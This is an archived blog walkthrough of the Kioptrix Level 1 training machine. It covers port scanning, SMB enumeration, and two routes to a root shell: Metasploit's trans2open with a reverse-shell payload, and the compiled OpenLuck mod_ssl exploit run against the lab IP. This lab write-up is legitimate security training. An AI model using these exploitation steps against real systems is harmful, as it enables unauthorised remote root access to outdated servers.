# Kioptrix Lv1 Walkthrough

- **Source URL:** https://saif-qaher.medium.com/kioptrix-lv1-walkthrough-92f16a7bfb80?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250907205926/https://saif-qaher.medium.com/kioptrix-lv1-walkthrough-92f16a7bfb80
- **Fetched:** 2026-12-23
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/10808 (id 10808)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Kioptrix Lv1 Walkthrough

## Kioptrix Hacking Steps:

1. port scan
2. Enumeration
3. Research Potential Vulnerabilities
4. Exploit

## **1. Port Scan nmap**

`nmap -T4 -p- -A $ip`
now we have 80/443 http and 139 smb lets enumerate

## **2. Enumeration**

Enumerating web 80/443: \[nikto , dirseach, burpsuit\]

1. nikto (copy the output to cherrytree)

`nikto -h $ip` nothing work except the bufferOverflow vulnerability:

mod\_ssl/2.8.4 — mod\_ssl 2.8.7 and lower are vulnerable to a remote buffer overflow which may allow a remote shell.

we didn’t get any important information from ffuf or burpsuit.

## **Enumerate SMB: (nmap, metasploit, and smbclient)**

1. Enumerate smb using nmap

`sudo nmap -T4 -p 139 --script="smb-*" $ip`
→ CVE-2009–3103 is meant for windows machines so we will ignore it.

## 2. **Enumerate smb using metasploit**

```
msfconsole
use auxiliary/scanner/smb/smb_version
set rhost 10.0.2.4
run
```
now we know the SMB version: **Samba 2.2.1a**

## 3. Enumerate using smbclient

to list the shares then access it

`smbclient -L \\\\10.0.2.4\\`
try access Admin$

`smbclient \\\\10.0.2.4\\ADMIN$`
try access IPC$


smbclient \\\\10.0.2.4\\IPC$
no anonymous access is allowed for either IPC$ or ADMIN$

— — — — — — — — — — — — — — — — — — —— — — — — — —

**Now lets see our notes:**

## **3. Research Potential Vulnerabilities**

## **3.1 Search for exploit for SMB Samba 2.2.1a**

`searchsploit samba 2.2`
There is trans2open exploits and we can use metasploit, so lets give it a try

`use linux/samba/trans2open`
I tried the staged meterpreter payload but it didn’t work so I changed it non-staged payload:


keep in mind that it may not work from the first try

`set payload linux/x86/shell_reverse_tcp`
to know the options enter options

`exploit`
## We got root shell :)

— — — — — — — — — — — — — — — — — — —— — — — — — — — — —— — — —

**Another way to gain access to the machine (mod ssl 2.8.4)**

## 3.1 search for exploit for mod\_ssl/2.8.4 → found two BufferOverflow exploits

- the one form exploit-db: [https://www.exploit-db.com/exploits/47080](https://www.exploit-db.com/exploits/47080)

→ It doesn’t work.

- OpenLuke: [https://github.com/heltonWernik/OpenLuck](https://github.com/heltonWernik/OpenLuck)

→ It work but need to try it multiple times to make a connection.

OpenLuke exploit:

Compile Openf#k3:

`apt-get install libssl-dev``gcc -o OpenFuck OpenFuck.c -lcrypto``./OpenFuck 0x6a 10.0.2.4 443 -c 40`
